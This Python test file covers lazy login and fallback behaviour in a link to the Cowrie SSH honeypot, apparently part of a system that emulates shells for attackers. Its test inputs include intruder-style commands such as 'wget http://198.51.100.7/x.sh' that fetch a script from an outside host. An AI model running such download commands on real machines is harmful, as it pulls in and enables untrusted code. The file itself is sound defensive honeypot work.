"""Cowrie is logged into on the first command that needs it, not at the attacker's login."""
from agent_manager.cowrie_agent import CowrieAgent
from shell.agents.cowrie_link import CowrieLink


class LazyCowrie:
    """A lazy CowrieAgent's contract: no shell until ensure(); a login bumps generation."""

    def __init__(self, login_works=True):
        self.available, self.generation, self.sent, self.logins = True, 0, [], 0
        self.shell, self._works = None, login_works

    @property
    def connected(self):
        return self.shell is not None

    def ensure(self):
        if self.shell is None:
            self.logins += 1
            if self._works:
                self.shell, self.generation = object(), self.generation + 1
            else:
                self.available = False
        return self.shell is not None

    def send(self, cmd):
        assert self.connected, "sent before the login"
        self.sent.append(cmd)
        return f"out of {cmd}", ""


def test_syncs_wait_for_the_first_command_that_needs_cowrie():
    cowrie = LazyCowrie()
    link = CowrieLink(cowrie)
    link.sync("mkdir /tmp/a")
    link.sync("chmod 700 /tmp/a")
    assert cowrie.logins == 0 and cowrie.sent == []

    out, agent = link.send("wget http://198.51.100.7/x.sh")
    assert (out, agent) == ("out of wget http://198.51.100.7/x.sh", "cowrie")
    assert cowrie.logins == 1
    # what was synced before the login reaches Cowrie first, in order
    assert cowrie.sent == ["mkdir /tmp/a", "chmod 700 /tmp/a", "wget http://198.51.100.7/x.sh"]


def test_a_failed_login_falls_back_and_is_not_retried():
    cowrie = LazyCowrie(login_works=False)
    link = CowrieLink(cowrie, fallback=lambda cmd: ("from the model", "on_device"))
    assert link.send("wget http://198.51.100.7/x.sh") == ("from the model", "on_device")
    assert link.send("wget http://198.51.100.7/y.sh") == ("from the model", "on_device")
    assert cowrie.logins == 1


def test_the_real_agent_does_not_log_in_until_asked():
    agent = CowrieAgent(port=1, lazy=True)       # nothing listens on port 1
    assert not agent.connected and agent.available
    assert agent.ensure() is False                # the login fails once, quietly
    assert agent.available is False and agent.ensure() is False
